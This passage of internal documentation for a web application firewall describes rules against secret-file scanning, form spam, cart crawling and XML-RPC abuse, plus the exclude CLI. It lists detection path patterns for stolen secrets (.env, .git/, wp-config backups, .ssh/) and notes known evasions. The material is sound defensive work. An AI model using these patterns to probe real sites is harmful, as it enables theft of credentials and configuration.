- A WebDAV target (`is_webdav_target`, shared with rule 403): a path with
  `/remote.php/` (Nextcloud / ownCloud), or a `webdisk.<domain>` Host under
  cfm.lua Step 0d's gates (a registrable domain, `proxysubdomains=1` +
  `proxysubdomainsoverride=0`). A sync client reads every file it syncs, a
  `.git/` or a `.env` included, with a plain GET. Outside those gates a
  `Host: webdisk.x` is the client's own word and the rule runs.
- A cPanel session path (`/cpsess<N>/…`): File Manager's viewer reads a
  customer's `.env` or `wp-config.php` there, on the panel ports and the
  proxy subdomains. A docroot holds no `/cpsess<N>/` directory, so the skip
  leaks nothing.
- `.env` templates; a name that only contains a secret name
  (`/blog/environment/`, `.envrc`, `id_rsa.pub`, `wp-config-sample.php`).
- A single-page app's runtime config: `/config.json`, `/config.js`,
  `/env.js`, `/env.json`, `/runtime-config.json`, `/firebase-config.json`,
  and the `.js` ones the browser loads too (`/runtime-config.js`,
  `/aws-exports.js`).
  The 2026-12-20 sweep asked for them more than for anything else, but sites
  on the fleet serve them to their visitors' browsers (greenstrom.gr,
  ivessel.ai, with 200), and a Firebase web config is public by design.
- A session path also covers cPanel's own database backup download
  (`/cpsess<N>/getsqlbackup/<db>.sql.gz`).

**To measure in the burn-in.** Shapes that match without being a secret,
to count before a promotion (narrow the match or write an exclude if they
show up):
- `*credentials.json` matches an API route such as
  `/api/user-credentials.json`.
- `/.ssh/` matches a code forge's dotfiles view
  (`/u/dotfiles/src/branch/main/.ssh/config`).
- `wp-config.` matches a non-copy outside WordPress (`/wp-config.json`, a
  slug such as `/blog/wp-config.php-explained`; WordPress slugs carry no dot).
- A POST matches git's smart HTTP served from a working tree
  (`POST /project/.git/git-upload-pack`), itself an exposure of the tree.

**Tiers.** Logonly for the burn-in, 2026-12-13 → 12-20. The read before the
promotion (cfm.waf.log, 6 nodes, 7 days): ~136 000 hits from ~54 000
addresses counted per node (orion 21 142, earth 50 265, virgo 23 761, mars 15 511, titan
14 713, rigel 10 718), every sampled one a scanner's; none of the four shapes
above from a visitor; no POST to a `.git` path; the GR/CY hits were scanners
(a residential range walking `.php.save` / `.git/` names on mars) or one
person reading their own `wp-config.php.bak-…` with curl (a 403 is right
there too). That day a GCP sweep reached PHP with thousands of these names
on every node, the first request per address served by the origin.

`block` since 2026-12-20: an edge 403 for that request only, with the ban
held per rule (`"hold": true`, `RULE_104 = 0`): the
sweeps rotate addresses faster than a per-address ban helps, and the malpath
challenge and its escalation stay what bans. `RULE_104 = 1` arms the 6h nft
ban. It runs late, after the held rules, so the promotion moved nothing else.
The promotion arms the rule on the panel ports too (CLAUDE.md §6); both edges
pass the decoded `ngx.var.uri`, query excluded, and a `/cpsess<N>/` path
(File Manager, the database backup download) never matches.

## Rule 202 — `rule_ua_quoted` (a User-Agent wrapped in quotes)

Family **`WAF_UA_QUOTED`** (`WAF_BAD_UA` until 2026-12-29), `block`, ban held. Fires when the
User-Agent's first byte is a double quote: `"Mozilla/5.0 (Macintosh; Intel Mac
OS X 10_15_7) … Chrome/142.0.0.0 Safari/537.36"` (nginx logs the quote as
`\x22`). No browser sends one; a quoted value pasted into a headless tool's
config does.

**Why.** A form-spam tool on every edge node (2026-11-26, one to one and a half
days of logs): ~7 300 requests from ~210 addresses, ~93 % of them Tor exits
(earth), the rest VPN / datacenter ranges. It fills Contact Form 7, comment,
WooCommerce / OpenCart / WHMCS registration and ticket forms, so the site
mails its text to third parties (myip.gr's WHMCS, ticket 623054); about a
quarter of the fleet's CF7 POSTs that day were its. Per-IP counting never sees
it: a few requests per address, one site visit each.

**Tiers.** `block` since 2026-12-29, after a month of logonly: ~3,500 distinct
requests on every node, no visitor. The ban is held (`RULE_202 = 0`): the
addresses are Tor exits. Its family is its own because a block rule in
`WAF_BAD_UA` would arm the ban of 201's blocks, and it is recorded behind every
armed block. The tool can drop the quotes in one edit, so this is a cheap tell,
not a defence.

## Rule 614 — `rule_unanswered` (a request that a rule could not be asked about)

`WAF_UNREAD:<why>`, `challenge_v2` since 2026-12-28 (operator). At `block` hold its ban (`hold`). cfm-edge's engine
(18, `phase: unanswered` in cfm-edge's `NATIVE-WAF.md`, "Engine 18") says when a rule that
acts could not be asked about a request, and why:

- `ENGINE`: the engine fell over before it could say anything of the request; logged only for a client who has solved a challenge, like the
  rest of this rule.
- `JUDGE`: the judge fell over on the request. This hit stands in for the verdict, with the strongest
  action of the rules that hit, a `block` too, whatever 614's own mode or exclude is. By default nobody is banned for it; a node that
  arms the family or the rule (`UNREAD`, `RULE_614` in `[waf_security]`) bans for it too. `kind=waf_no_answer what=judge` in the edge's error log, and `panicked`, which names what fell over;
- `BUDGET`: the request costs more work than the engine spends on one;
- `BODY`: its body can be read in more than one way, or not as far as the rule asks. A second
  body inside an uploaded file is 420's block already;
- `FAULT`: a rule on the request failed on it. A fault of ours: `edge_error_tail` with
  `panicked` names the rule, and after three the worker no longer runs it. (A rule on a body
  that fails ends the worker, and the request with it.)

Nothing else looks at such a request, and a sender could choose to be one: hence a challenge, which a person passes. After
clearance it is `logonly`.

- **`modes` in `configs/cfm-waf.rules`** sets each reason apart
  (`"modes": {"BUDGET": "block", "FAULT": "logonly"}`). Of several reasons the engine says the one
  with the strongest mode.
- **A hit only where one of the rules not asked would act on this request:** it is at a
  challenge or a block on this node (a tag's mode counts), decided by the engine, not excluded for the vhost,
  and not one that stands down on a plugin's installer. A vhost that excludes 420 has no
  `BODY` either: that shape is what 420 is about.
- **Not for what is not the sender's doing:** the engine or the body facts off, an older
  cfm-edge, a rule that the worker gave up.
- **A site owner cannot switch it off** (as `WAF_CVE` and `WAF_WEBSHELL`): with the site's WAF off it
  stands for the rules of those two that could not be asked, and for no other.
- **The evidence line** (`evidence rule=614`) has `tag=` and `rules=`, the rules not asked.
- **Measured before it shipped:** 0 of 16.4 million requests and of 26 million questions about
  a body, on three nodes from 2026-12-21 to 28.
- **On the panel ports it only logs** (2083, 2087, 2096 and their kin; operator, 2026-12-29).
  They challenge a browser that opens the panel (`/`, `/login`, `/cpanel`, `/whm`, `/webmail`),
  whatever the WAF says, and of the WAF they enforce blocks alone (`cfm_panel.lua` 2e). cPanel's
  API, SSO and transfers pass before the WAF is asked (`is_panel_api_or_sso`), so 614
  is about the rest. Such a request goes on, and the edge's error log has it as
  `[cfm_panel_waf] logonly=would_challenge_v2 … rule_id=614`. A block there only once those
  lines show who sends them. The proxy subdomains (`cpanel.`, `whm.`, `webmail.`) on 443
  are the web edge's, where it challenges.

## Rule 613 — `rule_content_type_repeated` (more than one Content-Type line)

`WAF_CT_ANOMALY:CT_REPEATED`, `block` since 2026-12-22, any method, edge 403
only (`HoldAutoblock`, `RULE_613 = 0`). It is the last block rule to run, so
an exploit on the same request keeps its own rule's headline and ban.

HTTP allows one Content-Type. When a request has two, Apache joins them
(`a, b`) before PHP reads them and another reader may take the first or the
last, so the WAF, the body facts and the application can each see a different
kind of body. No browser or HTTP library sends two.

Rule 604 also reports the shape (`CT_NON_STRING`) and only challenges it. A
client holding a clearance cookie passed there: a challenge-tier hit of a family
that is not high-risk is `logonly` after clearance. 604 is unchanged.
For a client that needs two lines, exclude 604 on the vhost: 613 stands down
with it (as it does where 604 is disabled). Excluding 613 alone leaves 604's
challenge. The panel ports read no per-vhost exclude. 613 arms the
`CT_ANOMALY` family, so an operator who sets 604 to `block` also gets its ban
(`RULE_604 = 0` holds it).

Measured before the block (2026-12-22, read only): `cfm.waf.log` of the 8 nodes
from 11-06 (one node from 12-08) held 5 such requests, 4 of them our own tests
and 1 a `POST /` to a server's bare address from a datacenter without a
User-Agent; the panel ports' log (12-16 to 12-22) held none. The log keeps one
line per IP a minute, and clients the WAF skips are not in it (the rule does
not see those either); a request an early block rule ended first is not counted.
Block tier also denies the request on the panel ports.

Not covered: one line holding a comma-joined value (`a, b`), which is what PHP
sees anyway and what the field reader reads.

## Rule 530 — `rule_wc_cart_get_crawl` (WooCommerce add-to-cart crawling)

Family **`WAF_CART_CRAWL`**, `challenge_v2` since 2026-12-15 for the
`NO_REFERER` tag only (below; the other tags `logonly`), a cost signal. WooCommerce adds to the
cart for any `add-to-cart=<id>` request, and listings print that link on every
product. Each crawled request starts a session and writes a cart, uncached,
at 1-3 s of PHP. One day on six nodes (2026-11-17): ~265 000 such GETs, mostly
self-declared crawlers (meta-externalagent, meta-webindexer,
SERankingBacklinksBot, ClaudeBot, Claude-SearchBot); the rest from rotating
residential addresses with a browser UA, one or two each (Imunify360's "GET
add-to-cart flood pattern": 7 082 addresses in two days on earth), which
per-IP counting never sees. ~37 h of backend time a day on mars.

**Matches** a `GET` / `HEAD` with `add-to-cart` in the query (name read as PHP
reads it, case-sensitive) and a value holding a digit. Tags: `CRAWLER` (a
self-declared bot UA); `NO_REFERER` (not a self-declared bot, no Referer, no
Fetch Metadata naming a site); `XSITE` (a browser UA with another site's
Referer, or with no Referer but `Sec-Fetch-Site: cross-site`, a link under a
no-referrer policy such as a webmail's; possibly a person).

**Stands down** for a shopper's click (a same-site Referer, or `Sec-Fetch-Site`
same-origin / same-site) and for a WooCommerce session or WordPress login
cookie, whatever the UA: an in-app browser can carry a crawler token, and a
person's click must never be tagged a crawler's. Same-site = the host or a
name under it, ignoring a leading `www.`, never its parent or a sibling under
a public suffix. The product page's own form POSTs `add-to-cart` in the body
and is out of scope.

**Not covered.** Every input is client-authored: a crawler forging a same-site
Referer or the cookie name is not counted. Acceptable for a cost signal, and
why no tag may key enforcement by itself. Bypass-list crawlers skip the WAF at
Step 0 and are not measured.

**Order.** Runs after every rule but 531, 612 included (its residential clients
are 612's population; ahead of it 530 took their headline and push). Count
530 from the headline and from `also_rule_ids`. **Push window:** the tag stays
in the push key and the window is an hour (`PUSH_COOLDOWN_FAMILY`, logonly
tier only): at ~1 request per IP per minute a 60 s window pushed ~80 k history
rows a day on mars. The burn-in counts clients per hour, not requests.

**The `CRAWLER` redirect (since 2026-11-24).** After the burn-in (~416 000
hits in 96 h on seven nodes, meta-externalagent the top source on every one),
a request tagged `CRAWLER` gets a **301 to the same URL without
`add-to-cart`** (`cfm.lua`, right after the WAF): the shop writes no session
and cart, and the page stays reachable. On 2026-11-24 meta-externalagent
alone made ~27 000 such writes on titan in three hours. The hit is still
logged and pushed as logonly (`X-CFM-Action: cart_crawl_redirect`, `up=cfm_redirect`
in the access log). The redirect:
- only follows a logonly verdict: a stronger hit keeps its own answer;
- never applies behind a trusted proxy (Cloudflare): a CDN cache rule that
  ignores `Cache-Control` could serve it to shoppers on the same URL (the
  anastasiadi.gr incident, CLAUDE.md §6). It carries `Cache-Control:
  no-store` and `Vary: User-Agent` for any other cache. **Residual:** a CDN
  the edge does not trust (Bunny, Fastly, a customer's Varnish) looks like a
  direct client, so a "cache everything, ignore origin headers" rule there
  could still cache the 301. That is the gap analysis's W4 ("never ban a CDN
  node as a client", `docs/imunify360-gap-analysis.md`);
  `wc_cart_crawl_redirect = false` is the switch if it happens;
- answers before Step 3: a crawler the daemon blocks or challenges gets the
  301 first, and the block or challenge on the URL it is sent to;
- strips every field PHP registers as `add-to-cart` (an array form, an
  encoded name) through the same reader that found it, keeps the other
  fields as sent, and sends a path with leading slashes collapsed (`//x/`
  would be another site's URL).

**`NO_REFERER` is challenged (`challenge_v2`, since 2026-12-15).** The
three-day read to 12-15 (7 of 8 nodes, every WooCommerce node): ~320 000
`add-to-cart` GETs from ~216 000 addresses on dozens of shops a node (titan
96 k, orion 71 k, rigel 64 k, mars 39 k, earth 30 k), rotating residential and
proxy networks (Byteplus, Zenlayer, NTT, GTT, RCN, Cox, hundreds more), two
fingerprints carrying most of it. On orion, of 17 020 of their visits in the
client ledger: 96 % one page, 99 % no asset, 99 % no cookie, no Referer,
though 94 % sent Sec-Fetch-Mode (real browsers); none of the 47 714
addresses had ever solved a challenge with input. The rule's `modes`
keep everything else at `logonly` whatever the rule's mode:
`CRAWLER` (its 301 follows a logonly verdict), `XSITE` (a link from another
site: an ad, a comparison site, a webmail under a no-referrer policy,
possibly a person) and a named in-app browser's `NO_REFERER` (a link in an
app's post or ad opens with no Referer: TikTok, Google Mobile Ads, Pinterest,
and for 530 also Facebook / Instagram (`FBAN`, `FBAV`, `FB_IAB`,
`Instagram`), LinkedIn, Snapchat, LINE). A shopper browsing the shop is never
tagged (the stand-downs above). **Who pays:** a person opening a direct
`add-to-cart` link with no Referer and no `Sec-Fetch-Site` naming a site,
outside those apps: a "buy now" in a desktop mail client, a typed or
bookmarked link, a link-preview fetcher not on the crawler list, an old
Safari (no Fetch Metadata) on a shop with a no-referrer policy. **Scope of
a hit:** like every WAF challenge tier, the push puts the address (the full
address, not its /64) under challenge on every web host of the node for
`default_ttl_sec` (600 s) and marks it v2 for 15 minutes, so someone else
behind the same address (a CGNAT, a residential exit the farm rents) without
a clearance cookie is challenged there too; a client that already holds
clearance is not. The challenge tier never feeds `waf_security` (no ban).
A farm evades it by forging a stand-down (a same-site Referer or Fetch
Metadata, a cart cookie, an in-app token): it is then logged, never
challenged; the burn-in watches the NO_REFERER share for that.
`RULE_530 = logonly` in `[waf]` turns it back to measurement. `WC_CART_CRAWL_REDIRECT = 0` there turns
the redirect off. No family block rule is planned, so
`waf_security` never arms the family.

**meta-externalagent's node cap (since 2026-11-24).** The per-vhost Meta
budgets (10 pages/s, 30 connections per vhost) never bound it: it spreads over
every shop on a node, ~0.4 pages/s each. On 2026-11-24 it sent titan ~530
pages a minute for three hours at ~1.5 s of PHP each (~13 PHP workers, 16% of
the origin's time), and titan and orion hit 100% CPU. The edge confs give it
one budget for the whole node: **2 pages/s, burst 10, 6 connections**, then
429 (in `throttle.log`). Pages only: its images / css / js keep the image
budget. facebookexternalhit, meta-externalads and the in-app browsers (FB_IAB,
the `fbsv.net` forward proxies) never take this key. The rates are in the
confs (`meta_ext_node_rps`, `meta_ext_node_conn`), so a change is a conf
change.

**meta-webindexer takes the same node cap, under its own key (since
2026-11-24).** Meta AI's search indexer was in no Meta budget at all, per
vhost or per node. A read of 7 nodes on 2026-11-23/24 put the origin cost
of each Meta crawler at:

| Crawler | Average concurrent origin requests | Budget |
|---|---|---|
| meta-externalagent | ~21 across the fleet (5.3 on titan, 5.6 on orion) | node cap |
| meta-webindexer | ~8 (2.1 on titan, 1.8 on orion), mostly at night | node cap (new) |
| facebookexternalhit (link previews) | ~3.5 | per vhost |
| meta-externalads (ads) | ~0.45 | per vhost |
| facebookcatalog | ~0 | per vhost |

On titan the Meta crawlers together kept ~8 origin requests busy, against
12–25 for the whole node at a normal hour. meta-webindexer now counts as a
Meta crawler on the per-vhost budgets (`$is_meta_crawler` 2), and on the node
gets 2 pages/s, burst 10, 6 connections of its own: the two crawlers' keys
share the zones, never a budget. Link previews, ads and the catalog keep
their per-vhost budgets only: they are the paid side, and cost little. The
in-app browsers (real users) take no crawler budget at all.

Two things to know:
- **Visibility in Meta AI search.** The indexer's night runs will now meet
  429s, and Meta may crawl less or drop pages that keep answering 429. After
  a deploy, count meta-webindexer's 429s in `throttle.log` (it logs only
  429s) against its requests in the access log, across the fleet for a few
  days. If the share is high, raise its rate.
- **A spoofed UA can starve the real crawler.** Each crawler has one key per
  node, so anyone sending that UA at 2 pages/s or more from any address keeps
  the real crawler at 429 on that node. This was already true of
  meta-externalagent. It is acceptable for a soft throttle; if it matters,
  the fix is a key gated on Meta's ASN (AS32934), not a map change.

## Rule 531 — `rule_wc_wishlist_get_crawl` (wishlist-link crawling)

Family **`WAF_WISHLIST_CRAWL`**, `challenge_v2` for `NO_REFERER` since
2026-12-29, `logonly` for `CRAWLER`, `XSITE` and an in-app browser, as 530. Rule
530's crawl on the wishlist link: a `GET` / `HEAD` with `add_to_wishlist=<id>`
in the query (YITH WooCommerce Wishlist prints it on every product). Each
request runs the shop, uncached unless the micro tier is armed. It is 530's detector on another field: the
same tags (`CRAWLER` / `NO_REFERER` / `XSITE`), the same stand-downs (a
same-site Referer or `Sec-Fetch-Site`, a WooCommerce session or login
cookie), the same hourly push window and the same limits.

- **Next to 530.** A link that carries both fields is 530's and is counted
  once. 531 takes it when 530 is disabled, excluded on the vhost, or did not
  tag it.
- **No redirect** for `CRAWLER` (530's 301 never follows a 531 hit). On a link
  with both fields 530's 301 drops only `add-to-cart`, so a crawler that
  follows it arrives again as a 531 `CRAWLER`.
- **Serves as without it.** Alone (or with 337), a logonly 531 hit leaves the
  micro cache open, unlike 530's (`cfm.lua` `identity_only`).
- **Why.** In the first 10-15 minutes of 2026-12-26 on the 7 WooCommerce nodes, of
  the GETs with a browser UA ~98 % of the `add-to-cart` ones were challenged
  and ~68 % of the `add_to_wishlist` ones reached the shop.
  polykarpos-bio.gr (virgo) took 13,387 of them from 7,457 addresses in under
  eight hours and answered ~6,800 requests with 508 (its resource limit), more
  than a third of its other browser requests among them; a traffic rule on
  `/*?add_to_wishlist` (`challenge_v2`) holds it until 2027-01-01.
- **What the burn-in said.** ~452,500 hits in three days on the 8 nodes; on the
  three where clients could be read, no GR/CY visitor among them
  (`docs/waf-rules-ledger.md`). To watch now: a shopper whose browser sends no
  Referer solves one challenge, and a cleared client's hit, converted to
  logonly, takes its page out of the micro cache (as 530's does).
- **What a hit counts.** One address per tag, hour and node, not requests and
  not hosts: an address on two shops within the hour is logged on the first.
  Count 531 from the headline and from `also_rule_ids` (612 owns the headline
  when both match, the tag is then lost, and a 612 push within the hour
  swallows it). Never subtract the hits from the access log's total to get
  the people: the units differ.
- Like 530 it is a cost signal on client-authored inputs: never a block rule,
  never armed for `waf_security`.

## XML-RPC rules (510-512) and the Jetpack carve-out

Family `WAF_AUTH_BURST`, all `block`: 510 `system.multicall`, 511
`pingback.ping`, 512 a POST rate (6 a minute per client across the server's
vhosts; an IPv6 client is its /64, `docs/edge-ipv6.md`).

**510 / 511 read method names as WordPress's IXR_Message does**
(cfm-edge `modules/cfm_waf/src/login.rs`, one linear pass over IXR's parser events, after
dropping one `<?xml…?>` from the first 100 bytes). Every name is checked (IXR
calls the last), so entities, CDATA, comments and padding read as WordPress
reads them. The body-wide match on the first 2 KB stays (a multicall's calls
are strings in its params).

**Padding.** The edge reads 32 KB (`waf_body_max_len`). A call cut there whose
last visible method name is none, or not one of the big-body calls
(`wp.uploadFile`, `metaWeblog.newMediaObject`, new / edit post, page or
comment), was padded: 510 reports it at `logonly`
(`AUTH_WP_XMLRPC_HIDDEN_METHOD`, burn-in before it blocks; clients write the
name in the first hundred bytes or so). Those logonly 510 hits never feed
autoblock; 512 still counts the POSTs. **Not covered:** a decoy that *is* a
big call (`wp.uploadFile` up front, `system.multicall` past the cut) reads as
the big call, and only 512 applies; closing it needs the body past the cut,
which the edge does not keep.

**511 blocks but does not ban** (`HoldAutoblock`, `RULE_511 = 0`): WordPress
sends `pingback.ping` itself (UA `The Incutio XML-RPC PHP Library --
WordPress/x`) when a post links to our sites, and the ban hit the sender's
shared hosting server, every port. A UA carve-out was rejected (a one-line
spoof; `ALLOW_UA_CONTAINS` exempts every family). The block is recorded after
every armed block rule (`st.xmlrpc_pingback`), so a pingback carrying an armed
payload (329) is banned by that rule. A real pingback (last `methodName` is
`pingback.ping`, body seen whole) that 511 stops never counts toward 512 and
leaves a 10 s IP decision (`block_ttl_sec`), not 30 min; anything else still
counts. Decision record: `docs/waf-autoblock-design.md`.

**Jetpack.** 510-512 skip Jetpack's own traffic (the engine says that a request carries its
marks, `is_jetpack_ip` whether it comes from its networks): a Jetpack marker (`?for=jetpack`, a Jetpack /
WordPress.com UA, the word in the body) **from a Jetpack network**, the ranges
in `https://jetpack.com/ips-v4.txt` (eight IPv4 ranges, read 2026-10-09). A
marker alone is not enough (any client can add one). If Jetpack changes its
ranges, set them in `[waf]` of `detectors.conf`:

```ini
XMLRPC_JETPACK_NETS = 192.0.64.0/18, 195.234.108.0/22, ...
```

This is the one place the ranges are hard-coded: the traffic-rules xmlrpc
lockdown preset (`rules-model.js`) takes them as operator input on purpose,
since an allow rule there opens the whole path.

**Counters.** The burst counters (501, 502's repeated HEAD, 512) are cfm-edge's
(`cfm_waf_rate_v1`): one atomic count per client, rule and tag, in a window its first hit opens. A window under 1 s counts as 1 s, and the
first hit only opens the window (a threshold of 1 still needs a second hit).

## Per-vhost rule exclusions

Operators can suppress specific WAF rules on specific hosts/paths without disabling the whole WAF for that scope. This solves the canonical "scraper triggers `WAF_PROXY_HDR` on one site" pattern (2026-05: a distributed scraper from AS200373 / 3xK Tech sent malformed `X-Forwarded-For` values to one shop, vitolighting.com, and made a third of the fleet's WAF events) — keep the rest of the ruleset hot, drop just the noisy rule on the affected host.

### Data model

`internal/webdetector/exclude_store.go`'s `excludeEntry` carries an optional `RuleIDs []int`:

| Entry shape | Meaning |
|---|---|
| `RuleIDs == nil` | **Whole-WAF skip.** All WAF rules suppressed for this host/path. The legacy "WAF off for this vhost" case. |
| `RuleIDs == []int{}` (zero length but non-nil) | Stored as `nil` by `normalizeRuleIDs`; never round-trips as empty. |
| `RuleIDs == [101, 320, …]` | **Rule-scoped skip.** Only the listed `waf_rule_id`s are suppressed; everything else still fires. |
| `Mode != ""` | Not switched off: the rules do **another thing** there ("Another mode for one site", below). |

Whole-WAF wins on collision. Two rule-scoped entries on the same host/path get merged via `MatchWAFRules` (sorted, deduplicated union).

### CLI

```
cfm webtop waf exclude list
cfm webtop waf exclude add    <value> [--type host|path] [--rule N|Nxx|N-M ...] [--scope host ...] [--mode off|logonly|challenge|challenge_click|block]
cfm webtop waf exclude remove <value> [--type host|path] [--rule N|Nxx|N-M ...] [--scope host ...]
```

`<value>` is matched at a domain/path **boundary** (not a raw substring), or
as a glob when it contains `*` (any run without a `/`) or `?` (one character that is none); `[`, `]` and `\` are plain
text (until 2026-12-31 the daemon read `[abc]` as a set of characters, and the edge did not). Case does not count, in Greek either. For `--type host` a literal is the
exact host or a dot-boundary subdomain suffix (`shop.gr` matches `shop.gr` and
`www.shop.gr`, never `myshop.gr` / `shop.gr.evil.com`); for `--type path` it is
the exact path or a path-segment prefix (`/admin` matches `/admin` and
`/admin/x`, never `/administrator`). `--type host` matches against the request
host; `--type path` matches against the request path. `--type` defaults to
`host`.
Each entry is single-axis on its `--type` — host **or** path — but `--scope`
adds an independent host filter on top, so you can pin a path exclusion to one
vhost without a unique path string (or a glob like `*/plexusnet/*`).

Omitting `--rule` creates a **whole-WAF** entry (legacy "WAF off for this
scope"). Pass `--rule` one or more times to create a **rule-scoped** entry
that suppresses only the listed `waf_rule_id`s.

`--scope <host>` (repeatable / comma-separated) restricts the entry to
specific vhosts — the third axis that lets you express the exact intersection
"rule N, on path P, for vhost H" (e.g. suppress rule 402 on
`/wp-admin/admin-ajax.php` for one migrating site only). Omitting it leaves the
entry admin-global (all vhosts), as before. **Admin-only in effect:** a scoped
(cPanel) token is always pinned to its own vhost set server-side, so a
`--scope`/`scope_hosts` value from a scoped caller is ignored — it can never
widen or redirect an exclude to another tenant's vhost. Because the qualifier
can only *add* a host filter, it never broadens an exclude.

A scope host is matched more narrowly than a `--type host` value: a literal is
that host and its `www.` alias only (`--scope shop.gr` takes `www.shop.gr`,
not `shop.shop.gr`; cPanel lists a domain without its `www.` name, and a
tenant's exclude written before 2026-11-19 holds only the bare domain), and one
containing `*` or `?` is an anchored glob with no alias (`*.shop.gr` takes every
sub-host, not `shop.gr` itself). A scope whose every
host is none (`shop[a`) takes no host; it does not
fall back to "every vhost". cfm-edge, which decides (`modules/cfm_waf/src/excludes.rs`, since 2026-12-31; its `NATIVE-WAF-EXCLUDES.md`), and the
daemon's own matcher (`waf_exclude_match.go`) apply the same rules, and both run `scripts/tests/fixtures/waf_exclude_scope.txt`,
`waf_exclude_value.txt` and `waf_exclude_client.txt`. An exclude for a path counts only for a request whose path is as the client sent it (for any other the
rules run; cfm-edge since 2026-12-31). The list reaches cfm-edge in a file, within about two seconds of a change
(`edge_health` `native-waf-excludes`); while the daemon is away the last one stays in force. Until the release whose
CHANGELOG says "the in-path WAF honours an exclude's `scope_hosts`", the edge
ignored them: a scoped path exclude applied on that path of every vhost, and a
scoped host exclude on every sub-host its value covers.

**Limits:** 2,000 entries on a server and 1 MB for the file the edge reads (site owners may fill 1,500 and three quarters of it, so the operator always has
room), 1,024 bytes in a value, 1,000 sites in one entry and 128 KB for one account (a host entry counts only the sites its value can match). An add over one is refused, as is every add
while the daemon cannot read its list. A change that cannot be saved is answered with an error; it holds, and is tried again every 10 seconds (a config
reload keeps it, a restart of the daemon before then loses it).

Rule-ID spec accepts:

- Bare ID: `--rule 320`
- Wildcard: `--rule 3xx` → expanded to 300-399 at parse time
- Range: `--rule 310-317`
- List: `--rule 320,3xx,605` (deduped)
- Repeat: `--rule 201 --rule 605` (merged)
- A CVE rule (10000+): its own id only, one the registry knows (`--rule 10033`);
  no range or group reaches that band. Operator only: a site owner's exclude
  of a `WAF_CVE` rule is refused.

### For some clients only: country, ASN

```
cfm webtop waf exclude add /api/import/ --type path --rule 402 --scope shop.gr --asn AS15169
cfm webtop waf exclude add shop.gr --rule 201 --country GR,CY
```

`--country` / `--asn` (API `country_in` / `asn_in`, the "from" box on the
Exceptions page) let the listed rules pass only for clients of these countries
or networks. Any value of a list matches; an entry with both lists needs both.
At most 64 values each. The reading is `exclude_client.go`
(`excludeEntry.coversClient`) and, at the edge, cfm-edge's
`excludes.rs`; both run `scripts/tests/fixtures/waf_exclude_client.txt`.

A country or an ASN holds good and bad clients alike, so such an entry
(decided 2026-12-24):

- names its rules, each one the registry knows (no `4xx` or range that covers
  a missing id): it never switches the whole WAF off;
- never names a `WAF_CVE` or `WAF_WEBSHELL` rule, or 614;
- names a real host name (or `*.<domain>`; not an address) or a path below the
  root;
- is the operator's only: a scoped token gets `403` and does not see it.

**What the edge does not know matches nothing, so the rule runs.** The country
and the ASN are known there only where cfm-edge's own table decides (`cfm edge
geo native on`, the default); an add on another node answers with a `note`
saying so.

**It is the WAF's exclude only.** The same client can still be challenged by
another part of CFM: in the test on rigel (2026-12-25) the excluded client sent
five requests without a User-Agent and got `CHALLENGE_NO_UA`. That needs a
challenge exclude. To try an exclude, first see the rule fire without it: 201
scores a missing `Accept` and `Referer` on a POST, not on a plain GET.

Remove such an entry with the same `--country` / `--asn`; without them the
command means the entry on every client.

**Older versions never widen it.** In the API send its type as `client-host` /
`client-path` (add and remove): an older daemon refuses that, where it would
ignore the two lists and mean every client. On disk its type is `client-host` /
`client-path`, which an older cfm drops (after a downgrade the entry is gone at
that cfm's next save: add it again). cfm-edge leaves out an entry
with a line it does not know, so it never applies one to every client either.

### Another mode for one site: `--mode` (2026-12-31)

An exclude is all or nothing, and while it is there nobody learns whether it is still needed. With `--mode` an entry says what the rules
do on that host or path **instead of being off**. The operator's only; a site owner neither writes nor sees it.

```
cfm webtop waf exclude add shop.gr --rule 701 --mode logonly             # look, log, stop nobody
cfm webtop waf exclude add /api/callback --type path --mode logonly      # the whole WAF there only logs
cfm webtop waf exclude add shop.gr --rule 612 --mode challenge           # or challenge_click, block
cfm webtop waf exclude add shop.gr --rule 701 --mode off                 # an exclude again
```

An add with `--mode` on an entry that is there changes its mode and nothing else (its expiry stays, unless the add has one); on the page (Exceptions) the
same is a choice in the entry's own row. An add without a mode (the vhost controls' WAF switch, for one) is refused where an entry
has one: that switch shows "Only logs". `remove` needs no mode, and the rule does again what it does everywhere.

| Mode | On that site |
|---|---|
| `off` (or none) | the rules are not counted: an exclude |
| `logonly` | nobody is stopped; `cfm.waf.log` has the hit. The only one that all rules can have at once (without `--rule`) |
| `challenge`, `challenge_click` | a ChallengeV2 page, or with the click. **Who solved it is through**, for a high-risk family too, where a challenge turns into a block elsewhere. Where the rule does another thing elsewhere it is that site's alone: no decision stays on the address, so no other site of the server challenges for it. (501, logins: from the limit on they are refused with 403, challenge solved or not) |
| `block` | 403. **It bans nobody** where the rule does not block elsewhere, or a mistake on one site would cost a visitor the whole server: no `waf_security` ban, no decision on the address, and the 403s, logged `up=cfm_block_rule`, count for no 403 detector, as a traffic rule's |

**What would it have done?** Each hit of such a rule carries it: `"site_modes": ["701:challenge_v2"]` in `cfm.waf.log`, the history and the WAF
log page. `none`: nothing. It is no guess: the engine decides the request twice, first as if the site had set nothing. So **to find out whether an exclude is still needed**: set it to `logonly`, wait for the traffic it was made for, and read
`grep '"site_modes"' /var/log/cfm/cfm.waf.log`. Hits of real visitors: the rule still catches them. None, though they came: remove the entry. The log has one line per address and kind of
hit a minute (530, 531 and 612: an hour), so look for the visitors over some days, not for each request.

**An entry that does not expire takes no `ttl` with a new mode** (400): when the time is up the entry is gone, and with it the exclude it was. Change the mode, and
change it back.

**What counts where two entries say another thing of a rule:** one on a path before one on a host; of two alike, the one that does less. One for
all rules says nothing of a rule that is named, unless it alone is on the path. The whole WAF off is before everything. A site owner's exclude
of a rule on their site therefore wins over an operator's `block` there.

**To make a rule do more, set it on the host.** An entry on a path is for letting go.

**Rules that look at each other:** set for 329 it is for 333 too (the same, with a login's cookie), unless 333 is named itself, and set for 604 for 613. With 420 at `logonly`, 614 lets a body go that only 420 would refuse, as with an exclude; and
where 530 only logs, 531 is not asked about the same request. 511 at `logonly` leaves WordPress's own pingbacks
to 512, which counts them and bans, as an exclude of 511 does: set both. Of 312 to 317 the first that matches is the one that is reported: set them together (`--rule 312-317`).

**What it does not do:** switch on a rule that the rules file (or this node's `[waf]`) has `disabled`; make a tag that a rule only
ever logs do more. The panel ports read no excludes and no modes.

**Older versions never misread it.** In the API its type is `mode-host` / `mode-path` (`mode-client-host` with a country or an ASN) next to `mode=`; an older
daemon refuses that, where it would switch the rule off. On disk likewise: an older cfm drops the entry at its next save. A cfm-edge before engine 24
leaves it out of what it reads, and the rule does what it does everywhere. The code: `waf_site_mode.go`, `MatchWAFModes`; cfm-edge's `NATIVE-WAF-EXCLUDES.md`, "Another mode".

### Worked example — desktop-client false positive

